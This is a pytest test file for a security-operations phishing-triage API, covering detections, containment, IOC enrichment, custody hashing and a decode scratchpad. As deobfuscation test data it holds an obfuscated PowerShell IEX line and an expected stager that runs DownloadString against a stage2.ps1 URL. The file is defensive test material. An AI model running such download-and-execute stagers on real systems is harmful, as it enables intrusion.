from __future__ import annotations

from fastapi.testclient import TestClient
from sqlalchemy import select
from sqlalchemy.orm import Session

from app.database import EvidenceLockerItem


def test_macro_spearphish_eml_deobfuscation_and_c2_beacon(client: TestClient) -> None:
    resp = client.get("/api/v1/workbench")
    assert resp.status_code == 200
    data = resp.json()
    dossier = data["active_dossier"]

    assert dossier["case"]["case_number"] == "CASE-2026-401"
    eml = dossier["email"]
    assert eml["authentication"] == {"spf": "fail", "dkim": "fail", "dmarc": "fail"}
    assert eml["lookalike"]["is_lookalike"] is True
    assert eml["lookalike"]["impersonated_brand"] == "acme-corp.com"
    assert any(lnk["deceptive_mismatch"] for lnk in eml["links"])
    assert eml["attachments"][0]["filename"] == "Q4_Bonus_Schedule.docm"
    assert len(eml["attachments"][0]["sha256"]) == 64

    # Verify UTF-16LE Base64 + caret + backtick de-obfuscation on PowerShell stager
    procs = dossier["edr"]["flattened_processes"]
    ps_proc = next(p for p in procs if p["pid"] == 7310)
    assert ps_proc["depth"] == 3
    assert ps_proc["deobfuscation"]["was_obfuscated"] is True
    assert "DownloadString('https://cdn-telemetry-edge.net/stage2.ps1')" in (
        ps_proc["deobfuscation"]["decoded_command"] or ""
    )

    # Verify C2 beacon periodicity math (5 callbacks ~60s apart -> low jitter CV)
    beacons = dossier["network"]["beacons"]
    assert len(beacons) == 1
    assert beacons[0]["is_periodic_beacon"] is True
    assert beacons[0]["callback_count"] == 5
    assert beacons[0]["jitter_cv"] <= 0.08

    hit_ids = {h["rule_id"] for h in dossier["detections"]}
    assert {"CB-DET-001", "CB-DET-002", "CB-DET-003", "CB-DET-004", "CB-DET-006", "CB-DET-008"} <= hit_ids


def test_aitm_and_lnk_dns_tunnel_cases_and_benign_zero_alerts(client: TestClient) -> None:
    # CASE-2026-402: Evilginx AitM OAuth lure
    r402 = client.post("/api/v1/cases/aitm_oauth_harvest/activate")
    assert r402.status_code == 200
    d402 = r402.json()["active_dossier"]
    assert any(p["action_type"] == "revoke_oauth_sessions" for p in d402["recommended_playbooks"])
    assert "CB-DET-002" in {h["rule_id"] for h in d402["detections"]}

    # CASE-2026-403: .pdf.lnk double-extension + LSASS MiniDump + High-Entropy DNS Tunnel
    r403 = client.post("/api/v1/cases/lnk_dns_tunnel_exfil/activate")
    assert r403.status_code == 200
    d403 = r403.json()["active_dossier"]
    assert d403["email"]["attachments"][0]["double_extension"] is True
    assert d403["network"]["dns_analysis"][0]["is_tunnel_or_dga"] is True
    assert d403["network"]["dns_analysis"][0]["max_entropy"] >= 4.2
    hit_ids_403 = {h["rule_id"] for h in d403["detections"]}
    assert {"CB-DET-007", "CB-DET-009"} <= hit_ids_403

    # CASE-2026-404: Benign SendGrid SaaS Invoice + signed IT PowerShell -> 0 alerts!
    r404 = client.post("/api/v1/cases/benign_vendor_invoice/activate")
    assert r404.status_code == 200
    d404 = r404.json()["active_dossier"]
    assert d404["email"]["authentication"]["dmarc"] == "pass"
    assert d404["detections"] == []


def test_containment_does_not_autoclose_and_undetermined_close_blocked(client: TestClient) -> None:
    resp = client.post(
        "/api/v1/cases/macro_spearphish_c2/contain",
        json={"action_type": "isolate_host", "target": "WKSTN-FIN-042"},
    )
    assert resp.status_code == 200
    dossier = resp.json()["active_dossier"]
    assert dossier["case"]["status"] == "contained"
    assert len(dossier["response_actions"]) == 1
    assert "falconctl --contain-host" in dossier["response_actions"][0]["vendor_cli"]

    # Closing while disposition is still 'undetermined' must fail
    bad_close = client.patch(
        "/api/v1/cases/macro_spearphish_c2/disposition",
        json={"status": "closed"},
    )
    assert bad_close.status_code == 400

    # Setting disposition then closing succeeds cleanly
    good_close = client.patch(
        "/api/v1/cases/macro_spearphish_c2/disposition",
        json={
            "disposition": "true_positive_contained",
            "status": "closed",
            "analyst_notes": "Endpoint isolated, scheduled task removed, credentials rotated.",
        },
    )
    assert good_close.status_code == 200
    assert good_close.json()["active_dossier"]["case"]["status"] == "closed"


def test_tuning_rule_requires_bounded_expiry_and_suppresses_hit(client: TestClient) -> None:
    # Missing expiration rejected
    no_exp = client.post(
        "/api/v1/tuning-rules",
        json={
            "rule_id": "CB-DET-001",
            "scope_field": "sender_domain",
            "scope_value": "acrne-corp.com",
            "justification": "Testing permanent wildcard rejection",
            "expires_in_days": None,
        },
    )
    assert no_exp.status_code == 400

    # Wildcard '*' rejected
    wildcard = client.post(
        "/api/v1/tuning-rules",
        json={
            "rule_id": "CB-DET-001",
            "scope_field": "sender_domain",
            "scope_value": "*",
            "justification": "Never allow global wildcard suppression",
            "expires_in_days": 14,
        },
    )
    assert wildcard.status_code == 400

    # Scoped 14-day tuning rule succeeds and marks CB-DET-001 suppressed
    ok_tune = client.post(
        "/api/v1/tuning-rules",
        json={
            "rule_id": "CB-DET-001",
            "scope_field": "sender_domain",
            "scope_value": "acrne-corp.com",
            "justification": "Temporary red-team phishing simulation window",
            "expires_in_days": 14,
        },
    )
    assert ok_tune.status_code == 200
    wb = ok_tune.json()
    hit_001 = next(
        h for h in wb["active_dossier"]["detections"] if h["rule_id"] == "CB-DET-001"
    )
    assert hit_001["suppressed"] is True


def test_unknown_intel_invariant_stix_defanging_and_sha256_custody_tamper(
    client: TestClient, db_session: Session
) -> None:
    # Ingest a custom case with an unindexed domain to verify Invariant #3 (unattributed_unknown)
    raw_custom_eml = (
        "From: alert@unindexed-mystery-domain-2026.org\n"
        "To: analyst@acme.io\n"
        "Subject: Custom Test\n"
        "Authentication-Results: mx.acme.io; spf=none; dkim=none; dmarc=none\n\n"
        "Check https://unindexed-mystery-domain-2026.org/status\n"
    )
    ing = client.post(
        "/api/v1/ingest",
        json={
            "title": "Custom Unknown IOC Check",
            "host_name": "WKSTN-TEST-09",
            "affected_user": "ACME\\soc.tester",
            "raw_eml": raw_custom_eml,
        },
    )
    assert ing.status_code == 200
    custom_dossier = ing.json()["active_dossier"]
    dom_ioc = next(
        i for i in custom_dossier["iocs"] if i["raw_value"] == "unindexed-mystery-domain-2026.org"
    )
    assert dom_ioc["verdict"] == "unattributed_unknown"
    assert dom_ioc["defanged_value"] == "unindexed-mystery-domain-2026[.]org"

    # Switch back to macro_spearphish_c2 and export STIX 2.1 + defanged Markdown Post-Mortem
    client.post("/api/v1/cases/macro_spearphish_c2/activate")
    exp = client.get("/api/v1/cases/macro_spearphish_c2/export")
    assert exp.status_code == 200
    pkg = exp.json()
    assert "198[.]51[.]100[.]42" in pkg["postmortem_markdown"]
    assert "hxxps://" in pkg["postmortem_markdown"]
    assert pkg["stix_bundle"]["type"] == "bundle"
    assert any(o["type"] == "indicator" for o in pkg["stix_bundle"]["objects"])

    # Verify intact SHA-256 Chain of Custody, then simulate out-of-band DB tampering!
    ok_custody = client.get("/api/v1/cases/macro_spearphish_c2/verify-custody")
    assert ok_custody.status_code == 200
    assert ok_custody.json()["valid"] is True

    first_block = db_session.scalar(
        select(EvidenceLockerItem)
        .where(EvidenceLockerItem.case_slug == "macro_spearphish_c2")
        .where(EvidenceLockerItem.seq == 1)
    )
    assert first_block is not None
    first_block.content_excerpt = "TAMPERED_EXCERPT_BY_INTRUDER"
    db_session.commit()

    broken = client.get("/api/v1/cases/macro_spearphish_c2/verify-custody")
    assert broken.status_code == 200
    assert broken.json()["valid"] is False
    assert broken.json()["broken_at_seq"] == 1


def test_ip_ownership_whois_cidr_and_unindexed_invariant(client: TestClient) -> None:
    # 1. Exact case IP ownership enrichment on workbench IOCs and SMTP hops
    wb = client.get("/api/v1/workbench").json()["active_dossier"]
    ip_ioc = next(i for i in wb["iocs"] if i["raw_value"] == "198.51.100.42")
    assert ip_ioc["ip_profile"]["owner_org"] == "Bulletproof-VPS Hosting B.V."
    assert ip_ioc["ip_profile"]["asn"] == "AS209854"
    assert ip_ioc["ip_profile"]["country_code"] == "NL"

    # 2. Live lookup endpoint supports defanged IPs, CIDR prefix blocks (AWS / SendGrid), and RFC 1918
    r_do = client.get("/api/v1/intel/ip/203[.]0[.]113[.]88")
    assert r_do.status_code == 200
    assert r_do.json()["owner_org"] == "DigitalOcean, LLC"

    r_aws = client.get("/api/v1/intel/ip/52.14.88.10")
    assert r_aws.status_code == 200
    assert r_aws.json()["owner_org"] == "Amazon Technologies Inc. (AWS)"
    assert r_aws.json()["asn"] == "AS16509"

    # 3. Unindexed public IP strictly reports 'Unindexed Public Allocation' (never fabricated!)
    r_unknown = client.get("/api/v1/intel/ip/93.184.216.34")
    assert r_unknown.status_code == 200
    assert r_unknown.json()["indexed"] is False
    assert r_unknown.json()["owner_org"] == "Unindexed Public Allocation"


def test_prioritized_analyst_guidance_and_what_not_to_do(client: TestClient) -> None:
    # C-401: Endpoint C2 case prioritizes host isolation #1 and warns against rebooting
    d401 = client.post("/api/v1/cases/macro_spearphish_c2/activate").json()["active_dossier"]
    assert d401["recommended_playbooks"][0]["priority"] == 1
    assert d401["recommended_playbooks"][0]["action_type"] == "isolate_host"
    assert "why_recommended" in d401["recommended_playbooks"][0]
    assert "reboot" in d401["analyst_guidance"]["avoid_mistake"].lower()

    # C-402: AitM link-only case prioritizes Okta session revocation #1 and warns NOT to re-image
    d402 = client.post("/api/v1/cases/aitm_oauth_harvest/activate").json()["active_dossier"]
    assert d402["recommended_playbooks"][0]["action_type"] == "revoke_oauth_sessions"
    assert "re-imaging" in d402["analyst_guidance"]["avoid_mistake"].lower()


def test_fleet_blast_radius_kill_chain_sla_timeline_and_scratchpad(client: TestClient) -> None:
    d401 = client.post("/api/v1/cases/macro_spearphish_c2/activate").json()["active_dossier"]

    # 1. Unified chronological timeline & MTTD / SLA target
    assert len(d401["timeline"]) >= 7
    assert d401["sla"]["target_minutes"] == 15
    assert d401["sla"]["mttd_seconds"] == 236  # 14:02:04 -> 14:06:00 (3m 56s)
    assert d401["sla"]["mttd_display"] == "3m 56s"

    # 2. Fleet blast-radius hunt shows 2 unopened mailboxes to purge for acrne-corp.com
    hunt = d401["fleet_blast_radius"]
    assert hunt["queried_indicator"] == "acrne-corp.com"
    assert hunt["mailbox_hit_count"] == 4
    assert hunt["unopened_mailboxes_to_purge"] == 2

    # Unindexed custom indicator strictly reports 0 fleet hits (never fabricated)
    r_hunt_unknown = client.get("/api/v1/hunt?indicator=totally-unseen-domain-991.net")
    assert r_hunt_unknown.status_code == 200
    assert r_hunt_unknown.json()["indexed_in_fleet"] is False
    assert r_hunt_unknown.json()["mailbox_hit_count"] == 0

    # 3. Analyst Quick-Decode & Defang Scratchpad decodes URL-encoded + caret/backtick + defangs IPs with owner
    r_pad = client.post(
        "/api/v1/scratchpad/decode",
        json={
            "raw_text": "p^o^w^e^r^s^h^e^l^l -c I`E`X https%3A%2F%2F203.0.113.88%2Flogin%3Fuser%3Dvictim%40acme.io"
        },
    )
    assert r_pad.status_code == 200
    pad = r_pad.json()
    assert "url_percent_decoded" in pad["transforms_applied"]
    assert "stripped_cmd_caret_evasion" in pad["transforms_applied"]
    assert "https://203.0.113.88/login?user=victim@acme.io" in pad["decoded_text"]
    ip_item = next(x for x in pad["defanged_iocs"] if x["ioc_type"] == "ipv4")
    assert ip_item["defanged_value"] == "203[.]0[.]113[.]88"
    assert "DigitalOcean" in (ip_item["owner_summary"] or "")



